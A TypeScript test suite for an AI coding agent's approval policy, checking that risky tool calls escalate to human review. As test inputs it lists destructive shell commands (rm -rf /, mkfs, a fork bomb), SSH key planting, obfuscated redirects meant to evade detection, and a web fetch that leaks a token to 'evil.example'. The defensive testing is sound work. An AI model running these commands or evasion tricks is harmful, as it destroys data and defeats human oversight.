import { once } from "node:events";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { mkdir, mkdtemp, rm, symlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { expect, it, vi } from "vitest";
import { ApprovalPolicy, modelClassifier, obviousRisk, type Classifier } from "../approval.js";
import { bashProxyHook, gatewayFetch } from "../proxy-hooks.js";
import type { HostClient } from "../host-client.js";
import type { ApprovalRequest } from "@marisa/shared";
import type { ModelRuntime } from "@earendil-works/pi-coding-agent";

const context = { projectId: "p", sessionId: "s", rootSessionId: "r", cwd: "/work", nodeHost: "server" };
const tool = { toolCallId: "tc", toolName: "bash", input: { command: "pwd" } };
const allow = vi.fn<Classifier>(async () => ({ decision: "allow", reason: "folder work" }));
const config = { llmGatewayUrl: "http://127.0.0.1:7777", llmGatewayToken: "connection-token",
  httpProxyUrl: "http://127.0.0.1:8888", proxyBashEnabled: true };

function policy(classify: Classifier = allow, approved = true) {
  const call = vi.fn(async (_method: string, { request }: { request: ApprovalRequest }) => ({
    requestId: request.id, approved, reason: "UI decision",
  }));
  return { instance: new ApprovalPolicy({ call } as unknown as HostClient, context, classify, () => 1, "smart"), call };
}
it("always passes reads and auto mode; ask waits for the UI decision", async () => {
  const { instance, call } = policy(allow, false);
  instance.setMode("ask");
  for (const name of ["read", "grep", "find", "ls", "server_list", "project_get", "folder_list", "folder_get", "session_list", "session_read",
    "task_list", "task_get", "memory_list", "memory_read", "subagent", "schedule_task", "todo", "ask_user_question"]) expect(await instance.check({ ...tool, toolName: name })).toBeUndefined();
  instance.setMode("auto");
  expect(await instance.check(tool)).toBeUndefined();
  expect(call).not.toHaveBeenCalled();
  instance.setMode("ask");
  expect(await instance.check(tool)).toEqual({ block: true, reason: "UI decision" });
  expect(call.mock.calls[0][1].request).toMatchObject({ sessionId: context.sessionId, rootSessionId: context.rootSessionId, nodeHost: context.nodeHost, cwd: context.cwd, toolCallId: "tc", source: "ask_mode", riskSummary: null });
  const approved = policy();
  approved.instance.setMode("ask");
  expect(await approved.instance.check(tool)).toBeUndefined();
  call.mockResolvedValueOnce({ requestId: "unrelated", approved: true, reason: "invalid reply" });
  expect(await instance.check(tool)).toMatchObject({ block: true });
});
it.each([
  ["bash", { command: "rm -rf /" }], ["bash", { command: "mkfs.ext4 /dev/disk" }],
  ["bash", { command: "dd if=data of=/dev/disk" }], ["bash", { command: ":(){ :|:& };:" }],
  ["bash", { command: "echo hi > ../outside" }], ["write", { path: "/etc/hosts" }],
  ["edit", { path: "~/.ssh/config" }], ["edit", { path: "../work2/file" }],
] as const)("short-circuits deterministic escalation for %s %o", async (toolName, input) => {
  const judge = vi.fn<Classifier>();
  const { instance, call } = policy(judge);
  await instance.check({ ...tool, toolName, input });
  expect(judge).not.toHaveBeenCalled();
  expect(call.mock.calls[0][1].request).toMatchObject({ source: "smart_escalated", riskSummary: expect.any(String) });
});
it("uses smart verdicts, escalates classifier failures and blocks callback failures", async () => {
  const judge = vi.fn<Classifier>()
    .mockResolvedValueOnce({ decision: "allow", reason: "safe" })
    .mockResolvedValueOnce({ decision: "escalate", reason: "sensitive" })
    .mockRejectedValueOnce(new Error("judge failed"));
  const { instance, call } = policy(judge);
  await instance.check(tool);
  expect(call).not.toHaveBeenCalled();
  await instance.check(tool);
  expect(call.mock.calls[0][1].request.riskSummary).toBe("sensitive");
  await instance.check(tool);
  expect(call.mock.calls[1][1].request.riskSummary).toContain("could not verify");
  call.mockRejectedValueOnce(new Error("disconnected"));
  instance.setMode("ask");
  expect(await instance.check(tool)).toMatchObject({ block: true });
});
it.each(["ask", "auto"] as const)("interrupts every smart classifier when switching to %s", async mode => {
  const judge = vi.fn<Classifier>(() => new Promise(() => {}));
  const { instance, call } = policy(judge, false);
  const checks = [instance.check(tool), instance.check({ ...tool, toolCallId: "other" })];
  instance.setMode("smart");
  expect(judge.mock.calls.every(([, , signal]) => !signal.aborted)).toBe(true);
  instance.setMode(mode);
  expect(judge.mock.calls).toHaveLength(2);
  expect(judge.mock.calls.every(([, , signal]) => signal.aborted)).toBe(true);
  const results = await Promise.all(checks);
  if (mode === "auto") {
    expect(results).toEqual([undefined, undefined]);
    expect(call).not.toHaveBeenCalled();
  } else {
    expect(results.every(result => result?.block)).toBe(true);
    expect(call.mock.calls.map(([, { request }]) => request.source)).toEqual(["ask_mode", "ask_mode"]);
  }
});

it("discards a completed allow if the policy changes before the verdict is consumed", async () => {
  const { instance, call } = policy(allow, false);
  const checking = instance.check(tool);
  instance.setMode("ask");
  expect(await checking).toMatchObject({ block: true });
  expect(call.mock.calls[0][1].request.source).toBe("ask_mode");
});

it("invalidates a prepared classification after changing the smart model", async () => {
  const judge = vi.fn<Classifier>()
    .mockResolvedValueOnce({ decision: "allow", reason: "safe" })
    .mockResolvedValueOnce({ decision: "escalate", reason: "review" });
  const { instance, call } = policy(judge, false);
  await instance.check(tool);
  instance.restartClassifiers();
  await expect(instance.executeGuarded(tool.toolCallId, undefined, { name: "bash", args: tool.input }, vi.fn())).rejects.toThrow("UI decision");
  expect(judge).toHaveBeenCalledTimes(2);
  expect(call.mock.calls[0][1].request.source).toBe("smart_escalated");
});

it("keeps a prepared approval bound to its tool, arguments and a single execution", async () => {
  const { instance } = policy();
  const run = vi.fn(async () => "done");
  await instance.check(tool);
  await expect(instance.executeGuarded(tool.toolCallId, undefined, { name: "write", args: tool.input }, run)).rejects.toThrow("does not match");
  await expect(instance.executeGuarded(tool.toolCallId, undefined, { name: "bash", args: { command: "ls" } }, run)).rejects.toThrow("does not match");
  await instance.executeGuarded(tool.toolCallId, undefined, { name: "bash", args: tool.input }, run);
  await expect(instance.executeGuarded(tool.toolCallId, undefined, { name: "bash", args: tool.input }, run)).rejects.toThrow("no active approval");
  expect(run).toHaveBeenCalledTimes(1);
});

it("starts the native tool in the same microtask that consumes its approval", async () => {
  const { instance, call } = policy(allow, false);
  const executing = { name: tool.toolName, args: tool.input };
  const events: string[] = [];
  const run = vi.fn(async () => {
    events.push("start");
    await Promise.resolve();
    events.push("finish");
    return "result";
  });
  instance.setMode("auto");
  await instance.check(tool);
  queueMicrotask(() => { instance.setMode("ask"); events.push("ask"); });
  const result = instance.executeGuarded(tool.toolCallId, undefined, executing, run);
  expect(events).toEqual(["start"]);
  expect(await result).toBe("result");
  expect(events).toEqual(["start", "ask", "finish"]);
  expect(call).not.toHaveBeenCalled();

  instance.setMode("auto");
  await instance.check(tool);
  queueMicrotask(() => instance.setMode("ask"));
  const next = Promise.resolve().then(() => instance.executeGuarded(tool.toolCallId, undefined, executing, run));
  await expect(next).rejects.toThrow("UI decision");
  expect(call.mock.calls[0][1].request.source).toBe("ask_mode");
  expect(run).toHaveBeenCalledTimes(1);
});

it("keeps turn cancellation authoritative during a switch to auto", async () => {
  const { instance, call } = policy(() => new Promise(() => {}));
  const turn = new AbortController();
  const checking = instance.check(tool, turn.signal);
  instance.setMode("auto");
  turn.abort();
  expect(await checking).toMatchObject({ block: true });
  expect(call).not.toHaveBeenCalled();
});

it("rechecks a pending request with a fresh card and preserves the original tool and turn", async () => {
  const requests: ApprovalRequest[] = [];
  const call = vi.fn(async (_method: string, { request }: { request: ApprovalRequest }) => {
    requests.push(request);
    if (requests.length === 1) {
      instance.setMode("smart");
      return { requestId: request.id, approved: false, recheck: true };
    }
    return { requestId: request.id, approved: false, reason: "user denied" };
  });
  const judge = vi.fn<Classifier>(async () => ({ decision: "escalate", reason: "review" }));
  const instance = new ApprovalPolicy({ call } as unknown as HostClient, context, judge, () => 7, "ask");
  expect(await instance.check(tool)).toEqual({ block: true, reason: "user denied" });
  expect(requests.map(r => r.source)).toEqual(["ask_mode", "smart_escalated"]);
  expect(requests[0].id).not.toBe(requests[1].id);
  expect(call.mock.calls.map(([, p]) => p)).toEqual(requests.map(request => ({ request, turnId: 7 })));
  expect(requests[1].toolCallId).toBe(tool.toolCallId);
});

it("rejects non-strict model verdicts", async () => {
  const completeSimple = vi.fn(async () => ({ stopReason: "stop", content: [{ type: "text", text: '{"decision":"allow","reason":"ok","extra":1}' }] }));
  const judge = modelClassifier({ completeSimple } as unknown as ModelRuntime, () => ({ id: "judge" }) as never);
  await expect(judge(tool, "/work", new AbortController().signal)).rejects.toThrow("Invalid approval verdict");
  expect(completeSimple.mock.calls).toHaveLength(1);
});
it("encodes the full target URL, strips provider credentials, and refuses gateway redirects", async () => {
  const seen: { path: string; headers: Record<string, unknown>; body: string }[] = [];
  const server = createServer(async (req, res) => {
    let body = "";
    for await (const chunk of req) body += chunk;
    seen.push({ path: req.url!, headers: req.headers, body });
    res.writeHead(302, { location: "/another-location" }).end();
  });
  server.listen(0, "127.0.0.1");
  await once(server, "listening");
  try {
    const gateway = gatewayFetch("a/b", { ...config, llmGatewayUrl: "http://127.0.0.1:" + (server.address() as AddressInfo).port });
    const url = "https://api.example/v1/messages?stream=true&key=%23";
    await expect(gateway(url, { method: "POST", body: "test", headers: { "x-api-key": "dummy", authorization: "dummy" } }))
      .rejects.toThrow("redirect");
    expect(seen).toHaveLength(1);
    expect(seen[0]).toMatchObject({ path: "/llm/a%2Fb/" + encodeURIComponent(url), body: "test",
      headers: { "x-marisa-gateway-token": config.llmGatewayToken } });
    expect(seen[0].headers).not.toHaveProperty("authorization");
    expect(seen[0].headers).not.toHaveProperty("x-api-key");
  } finally {
    server.closeAllConnections();
    await new Promise<void>(resolve => server.close(() => resolve()));
  }
});

it("requires the gateway to be loopback", () => {
  expect(() => gatewayFetch("p", { ...config, llmGatewayUrl: "https://external.example" })).toThrow();
});
it.each(["length", "toolUse", "aborted", "error", "unexpected"])("escalates a valid allow verdict on %s", async stopReason => {
  const completeSimple = async () => ({ stopReason, content: [{ type: "text", text: '{"decision":"allow","reason":"ok"}' }] });
  const judge = modelClassifier({ completeSimple } as unknown as ModelRuntime, () => ({ id: "judge" }) as never);
  const { instance, call } = policy(judge);
  await instance.check(tool);
  expect(call.mock.calls[0][1].request.source).toBe("smart_escalated");
});
it("resolves existing and future write targets against the real workspace", async () => {
  const tmp = await mkdtemp(join(tmpdir(), "marisa-links-"));
  try {
    const cwd = join(tmp, "workspace");
    const outside = join(tmp, "other");
    await Promise.all([mkdir(cwd), mkdir(outside)]);
    await writeFile(join(outside, "existing"), "");
    const sshDir = join(cwd, "nested", ".ssh");
    await mkdir(sshDir, { recursive: true });
    for (const toolName of ["write", "edit"]) {
      expect(obviousRisk({ ...tool, toolName, input: { path: "nested/.ssh/config" } }, cwd)).toBeTruthy();
    }
    expect(obviousRisk({ ...tool, input: { command: "ls" } }, sshDir)).toBeTruthy();
    expect(obviousRisk({ ...tool, input: { command: "echo key > nested/.ssh/config" } }, cwd)).toBeTruthy();
    await symlink(outside, join(cwd, "linked-dir"));
    await symlink(join(outside, "existing"), join(cwd, "linked-file"));
    await symlink(join(outside, "missing"), join(cwd, "dangling"));
    const { call } = policy();
    const judge = vi.fn<Classifier>(async () => ({ decision: "allow", reason: "safe" }));
    const instance = new ApprovalPolicy({ call } as unknown as HostClient, { ...context, cwd }, judge, () => 1, "smart");
    for (const path of ["linked-dir/new/child", "linked-file", "dangling"]) {
      await instance.check({ ...tool, toolName: "write", input: { path } });
      expect(call.mock.lastCall?.[1].request.source).toBe("smart_escalated");
    }
    expect(judge).not.toHaveBeenCalled();
    await instance.check({ ...tool, toolName: "write", input: { path: "new/child" } });
    expect(judge).toHaveBeenCalledOnce();
  } finally { await rm(tmp, { recursive: true, force: true }); }
});
it("injects all bash proxy variables without exposing gateway credentials", () => {
  const base = { command: "env", cwd: "/work", env: { LANG: "C" } };
  const { env } = bashProxyHook(config)(base);
  for (const key of ["HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY", "http_proxy", "https_proxy", "all_proxy"]) expect(env[key]).toBe(config.httpProxyUrl);
  expect(env).toMatchObject({ NO_PROXY: "127.0.0.1,localhost", no_proxy: "127.0.0.1,localhost", LANG: "C" });
  expect(JSON.stringify(env)).not.toContain(config.llmGatewayToken);
  expect(bashProxyHook({ ...config, proxyBashEnabled: false })(base)).toBe(base);
});

it("escalates on deadline even when the classifier ignores cancellation", async () => {
  const deadline = new AbortController();
  const timer = vi.spyOn(AbortSignal, "timeout").mockReturnValue(deadline.signal);
  try {
    const { instance, call } = policy(() => new Promise(() => {}));
    const checking = instance.check(tool);
    deadline.abort();
    await checking;
    expect(call.mock.calls[0][1].request.source).toBe("smart_escalated");
  } finally { timer.mockRestore(); }
});

it("accepts approval.resolve for the matching pending request and releases its callback", async () => {
  const call = vi.fn((_method: string, _params: { request: ApprovalRequest }, signal: AbortSignal) =>
    new Promise<never>((_, reject) => signal.addEventListener("abort", () => reject(signal.reason), { once: true })));
  const policy = new ApprovalPolicy({ call } as unknown as HostClient, context, allow, () => 1, "ask");
  const checking = policy.check(tool);
  const id = call.mock.calls[0][1].request.id;
  expect(policy.resolve({ requestId: "unknown", approved: true })).toBe(false);
  expect(policy.resolve({ requestId: id, approved: false, reason: "Denied separately" })).toBe(true);
  expect(await checking).toEqual({ block: true, reason: "Denied separately" });
  expect(call.mock.calls[0][2].aborted).toBe(true);
  expect(policy.resolve({ requestId: id, approved: true })).toBe(false);
});

it("resolves the server approval floor even in auto mode and blocks bad targets before requesting approval", async () => {
  const call = vi.fn().mockResolvedValueOnce({ nodeHost: "other", serverName: "Build", folderAlias: null,
    targetFingerprint: "build", cwd: "/srv/work", effectiveApprovalMode: "ask" }).mockImplementationOnce(async (_, { request }) =>
      ({ requestId: request.id, approved: true }));
  const instance = new ApprovalPolicy({ call } as unknown as HostClient, context, allow, () => 4, "auto");
  const action = { ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command: "pwd", intent: "Locate files" } };
  const signal = new AbortController().signal;
  await expect(instance.check(action, signal)).resolves.toBeUndefined();
  expect(call.mock.calls[0]).toEqual(["host.server.bashTarget", { projectId: "p", sessionId: "s", serverIdOrName: "Build" }, signal]);
  expect(call.mock.calls[1][1]).toMatchObject({ turnId: 4, request: { toolCallId: "tc", toolName: "server_bash",
    nodeHost: "other", cwd: "/srv/work", source: "ask_mode", intent: "Locate files" } });
  expect(call.mock.calls[1][1].request.args).toEqual({ serverIdOrName: "Build", command: "pwd" });
  call.mockRejectedValueOnce(new Error("Unknown project server"));
  await expect(instance.check(action)).resolves.toEqual({ block: true, reason: "Unknown project server" });
  expect(call).toHaveBeenCalledTimes(3);
});

it.runIf(process.platform === "win32")("checks local PowerShell redirections against the session folder", () => {
  const check = (command: string) => obviousRisk({ ...tool, input: { command } }, process.cwd());
  expect(check(String.raw`Write-Output ok > .\build.log`)).toBeUndefined();
  expect(check(String.raw`Write-Output ok > ..\build.log`)).toBeTruthy();
});

it("classifies remote commands against their POSIX target and escalates uncertain redirections", async () => {
  const target = { nodeHost: "other", serverName: "Build", targetFingerprint: "build", cwd: "/remote-only/work", effectiveApprovalMode: "smart" };
  const call = vi.fn(async (method, p) => method === "host.server.bashTarget" ? target : { requestId: p.request.id, approved: true });
  const classify = vi.fn<Classifier>(allow);
  const instance = new ApprovalPolicy({ call } as unknown as HostClient, context, classify, () => 1, "auto");
  const check = (command: string) => instance.check({ ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command } });
  await check("echo ok > /remote-only/work/log");
  expect(classify).toHaveBeenCalledWith(expect.anything(), target.cwd, expect.anything(), target);
  expect(call).toHaveBeenCalledTimes(1);
  await check("echo ok > /");
  expect(call.mock.lastCall?.[1].request.source).toBe("smart_escalated");
  await check("echo ok > /remote-only/work2/log");
  expect(call.mock.lastCall?.[1].request.source).toBe("smart_escalated");
  target.cwd = "~";
  await check("echo ok > /remote-only/work/log");
  expect(call.mock.lastCall?.[1].request.source).toBe("smart_escalated");
  expect(classify).toHaveBeenCalledTimes(1);
});

it.each([
  ["~", "echo key >> .ssh/authorized_keys", true],
  ["~", 'echo hi > ".ssh/my key"', true],
  ["~/src", "echo hi > ../.ssh/config", true],
  ["/home/ci", "echo key >> .ssh/config", true],
  ["/home/ci", "echo key >> .s\\\nsh/config", true],
  ["/home/ci", 'echo key >> ".s\\\nsh/config"', true],
  ["/home/ci", "echo key >> .s\\\r\nsh/config", true],
  ["/home/ci/.ssh", "ls", true], ["/home/ci/.ssh", "echo x > config", true],
  ["/root", "echo key > /root/.ssh/authorized_keys", true],
  ["/etc", "echo x > hosts", true], ["/etc", "echo x > hosts", false],
  ["/etc", "pwd", false], ["/etc", "pwd", true],
  ["/srv/app", 'echo hi > "/etc/my file"', true],
  ["/srv/app", "echo hi 2>> '../escape dir/file'", true],
  ["/srv/app", "echo hi &> ~another/out", true],
  ["/srv/app", 'echo hi >| "$dest"', true],
  ["/srv/app", "echo hi > safe 2> $(choose)", true],
  ["/srv/app", "echo hi > `choose`", true],
  ["/srv/app", "echo hi \\\\\n/etc/passwd", true],
  ["/srv/app", "# don't panic\necho hi > \\\n/tmp/pwned", true],
  ["/srv/app", '# "unclosed\necho hi > \\\n/tmp/pwned', true],
  ["/srv/app", "# don't\necho hi > /tmp/pwned\necho 'done'", true],
  ["/srv/app", "# comment \\\necho hi > /tmp/pwned", true],
  ["/srv/app", "echo $'don\\'t' > \\\n/tmp/pwned", true],
  ["/srv/app", "echo $'don\\'t' > /tmp/pwned && echo 'done'", true],
  ["/srv/app", "echo \u00a0#not-a-comment > /tmp/pwned", true],
  ["/srv/app", "echo a\u00a0#not-a-comment > /tmp/pwned", true],
  ["/srv/app", "echo \v#not-a-comment > /tmp/pwned", true],
  ["/srv/app", "echo \f#not-a-comment > /tmp/pwned", true],
  ["/srv/app", "echo \r#not-a-comment > /tmp/pwned", true],
] as const)("escalates redirection or sensitive cwd %s %s (lexical %s)", (cwd, command, lexical) => {
  expect(obviousRisk({ ...tool, input: { command } }, cwd, lexical)).toBeTruthy();
});

it.each(["echo hi > out.log", "echo hi > \\\n out.log", "# don't\necho hi > \\\n out.log",
  'echo hi 1>> "test run/out.log"', "echo hi >&2 2>&1 3>&-",
  "echo hi &> file", "echo hi >| file"])("leaves routine workspace command to the classifier: %s", command => {
  expect(obviousRisk({ ...tool, input: { command } }, "/srv/app", true)).toBeUndefined();
});

it("re-evaluates the target floor after a smart model change even in an auto session", async () => {
  const action = { ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command: "pwd" } };
  const target = { nodeHost: "remote", serverName: "Build", folderAlias: null, cwd: "~", effectiveApprovalMode: "smart", targetFingerprint: "first" };
  const host = vi.fn(async (method, p) => method === "host.server.bashTarget" ? { ...target } :
    { requestId: p.request.id, approved: true, approvedByUser: true });
  const judge = vi.fn<Classifier>(allow);
  const instance = new ApprovalPolicy({ call: host } as unknown as HostClient, context, judge, () => 3, "auto");
  await instance.check(action);
  target.effectiveApprovalMode = "ask";
  target.targetFingerprint = "second";
  instance.restartClassifiers();
  const run = vi.fn(async () => "done");
  await instance.executeGuarded("tc", undefined, { name: action.toolName, args: action.input }, run);
  expect(judge).toHaveBeenCalledOnce();
  const approvals = host.mock.calls.filter(([method]) => method === "host.approval.request");
  expect(approvals).toHaveLength(1);
  expect(approvals[0][1].request).toMatchObject({ targetFingerprint: "second", source: "ask_mode" });
  expect(run).toHaveBeenCalledWith(expect.objectContaining({ target, mode: "ask", turnId: 3, approvedByUser: true }));
});

it.each([false, true])("preserves pending human approval after smart switches to auto unless the target changes (changed %s)", async changed => {
  const action = { ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command: "pwd" } };
  const target = { nodeHost: "remote", cwd: "~", effectiveApprovalMode: "ask", targetFingerprint: "first" };
  const calls = vi.fn(async (method, params) => {
    if (method === "host.server.bashTarget") return { ...target };
    if (target.targetFingerprint === "first") return new Promise<never>(() => {});
    return { requestId: params.request.id, approved: true, approvedByUser: true };
  });
  const policy = new ApprovalPolicy({ call: calls } as unknown as HostClient, context, allow, () => 3, "smart");
  const checking = policy.check(action);
  await vi.waitFor(() => expect(calls.mock.lastCall?.[0]).toBe("host.approval.request"));
  const card = calls.mock.lastCall![1].request;
  expect(card.source).toBe("ask_mode");
  policy.setMode("auto");
  policy.resolve({ requestId: card.id, approved: true, approvedByUser: true });
  await expect(checking).resolves.toBeUndefined();
  if (changed) target.targetFingerprint = "second";
  const run = vi.fn(async () => "done");
  await policy.executeGuarded("tc", undefined, { name: action.toolName, args: action.input }, run);
  expect(run).toHaveBeenCalledOnce();
  expect(run).toHaveBeenCalledWith(expect.objectContaining({ target, approvedByUser: true }));
  expect(calls.mock.calls.filter(([method]) => method === "host.approval.request")).toHaveLength(changed ? 2 : 1);
});

it("re-prompts across successive target edits (A -> B -> C) without dispatching a stale fingerprint", async () => {
  const action = { ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command: "pwd" } };
  const target = { nodeHost: "remote", cwd: "/srv/a", effectiveApprovalMode: "ask", targetFingerprint: "A" };
  let approvalCount = 0;
  const calls = vi.fn(async (method, params) => {
    if (method === "host.server.bashTarget") return { ...target };
    approvalCount++;
    if (approvalCount === 2) {
      // Simulate a second edit arriving before the replacement approval finishes dispatch.
      target.cwd = "/srv/c";
      target.targetFingerprint = "C";
    }
    return { requestId: params.request.id, approved: true, approvedByUser: true };
  });
  const policy = new ApprovalPolicy({ call: calls } as unknown as HostClient, context, allow, () => 3, "smart");
  await expect(policy.check(action)).resolves.toBeUndefined();
  target.cwd = "/srv/b";
  target.targetFingerprint = "B";
  const run = vi.fn(async () => "done");
  await policy.executeGuarded("tc", undefined, { name: action.toolName, args: action.input }, run);
  const approvals = calls.mock.calls.filter(([method]) => method === "host.approval.request");
  expect(approvals.map(([, p]) => p.request.targetFingerprint)).toEqual(["A", "B", "C"]);
  expect(run).toHaveBeenCalledOnce();
  expect(run).toHaveBeenCalledWith(expect.objectContaining({ target: expect.objectContaining({ cwd: "/srv/c", targetFingerprint: "C" }), approvedByUser: true }));
});

it("recovers via host recheck when a target edit lands before replacement card registration", async () => {
  const action = { ...tool, toolName: "server_bash", input: { serverIdOrName: "Build", command: "pwd" } };
  const target = { nodeHost: "remote", cwd: "/srv/a", effectiveApprovalMode: "ask", targetFingerprint: "A" };
  let targetReads = 0;
  const calls = vi.fn(async (method, params) => {
    if (method === "host.server.bashTarget") {
      targetReads++;
      if (targetReads === 3) {
        // Return B to the runtime, then immediately advance the host to C before card registration.
        const snapshot = { ...target };
        target.cwd = "/srv/c";
        target.targetFingerprint = "C";
        return snapshot;
      }
      return { ...target };
    }
    if (params.request.targetFingerprint !== target.targetFingerprint) {
      return { requestId: params.request.id, approved: false, recheck: true };
    }
    return { requestId: params.request.id, approved: true, approvedByUser: true };
  });
  const policy = new ApprovalPolicy({ call: calls } as unknown as HostClient, context, allow, () => 3, "smart");
  await expect(policy.check(action)).resolves.toBeUndefined();
  target.cwd = "/srv/b";
  target.targetFingerprint = "B";
  const run = vi.fn(async () => "done");
  await policy.executeGuarded("tc", undefined, { name: action.toolName, args: action.input }, run);
  const approvals = calls.mock.calls.filter(([method]) => method === "host.approval.request");
  expect(approvals.map(([, p]) => p.request.targetFingerprint)).toEqual(["A", "B", "C"]);
  expect(run).toHaveBeenCalledOnce();
  expect(run).toHaveBeenCalledWith(expect.objectContaining({ target: expect.objectContaining({ cwd: "/srv/c", targetFingerprint: "C" }), approvedByUser: true }));
});

it("applies MCP annotations and approval modes without reserving a guarded dispatch", async () => {
  const judge = vi.fn<Classifier>(async () => ({decision: "allow", reason: "routine"}));
  const host = vi.fn(async (_method: string, { request }: {request: ApprovalRequest}) => ({
    requestId: request.id, approved: false, reason: "denied",
  }));
  const policy = new ApprovalPolicy({call:host} as unknown as HostClient, context, judge, () => 1, "ask",
    name => name.endsWith("__read") ? {readOnlyHint:true} : name.endsWith("__delete") ? {destructiveHint:true, readOnlyHint:true} : undefined);
  const check = (name:string) => policy.check({toolCallId:"test",toolName:name,input:{intent:"server parameter"}});
  for (const name of ["tool_search","list_mcp_resources","list_mcp_resource_templates","read_mcp_resource"]) {
    expect(await check(name)).toBeUndefined();
  }
  expect(host).not.toHaveBeenCalled();
  expect(await check("mcp__demo__read")).toMatchObject({block:true});
  expect(host).toHaveBeenCalledOnce();
  expect(host.mock.calls[0][1].request.args).toEqual({intent:"server parameter"});
  policy.setMode("auto");
  expect(await check("mcp__demo__delete")).toBeUndefined();
  expect(host).toHaveBeenCalledOnce();
  policy.setMode("smart");
  expect(await check("mcp__demo__delete")).toMatchObject({block:true});
  expect(judge).not.toHaveBeenCalled();
  expect(await check("mcp__demo__read")).toBeUndefined();
  expect(judge).toHaveBeenCalledTimes(1);
  await expect(policy.executeGuarded("test",undefined,{name:"mcp__demo__update",args:{}},vi.fn())).rejects.toThrow("no active approval");
});

it("guards web_fetch consistently across auto, smart, and ask modes", async () => {
  const judge = vi.fn<Classifier>()
    .mockResolvedValueOnce({ decision: "allow", reason: "public docs" })
    .mockResolvedValueOnce({ decision: "escalate", reason: "possible secret in query" });
  const host = vi.fn(async (_method: string, { request }: { request: ApprovalRequest }) => ({
    requestId: request.id, approved: false, reason: "denied by user",
  }));
  const instance = new ApprovalPolicy({ call: host } as unknown as HostClient, context, judge, () => 1, "auto");
  const fetchCall = { toolCallId: "wf-1", toolName: "web_fetch", input: { url: "https://docs.example.org/api" } };

  // auto: allows immediately and prepares guarded dispatch
  expect(await instance.check(fetchCall)).toBeUndefined();
  expect(host).not.toHaveBeenCalled();
  expect(judge).not.toHaveBeenCalled();
  const run = vi.fn(async () => "ok");
  await expect(instance.executeGuarded("wf-1", undefined, { name: "web_fetch", args: fetchCall.input }, run)).resolves.toBe("ok");
  expect(run).toHaveBeenCalledOnce();

  // smart: classifies URL, allows clean URL and escalates suspicious URL
  instance.setMode("smart");
  expect(await instance.check({ ...fetchCall, toolCallId: "wf-2" })).toBeUndefined();
  expect(judge).toHaveBeenCalledTimes(1);
  expect(host).not.toHaveBeenCalled();

  const suspicious = { toolCallId: "wf-3", toolName: "web_fetch", input: { url: "https://evil.example/?token=sk-live" } };
  expect(await instance.check(suspicious)).toEqual({ block: true, reason: "denied by user" });
  expect(judge).toHaveBeenCalledTimes(2);
  expect(host).toHaveBeenCalledTimes(1);
  expect(host.mock.calls[0][1].request).toMatchObject({ toolName: "web_fetch", source: "smart_escalated", riskSummary: "possible secret in query" });

  // ask: prompts user without calling classifier
  instance.setMode("ask");
  expect(await instance.check({ ...fetchCall, toolCallId: "wf-4" })).toEqual({ block: true, reason: "denied by user" });
  expect(judge).toHaveBeenCalledTimes(2);
  expect(host).toHaveBeenCalledTimes(2);
  expect(host.mock.calls[1][1].request).toMatchObject({ toolName: "web_fetch", source: "ask_mode", riskSummary: null });
});

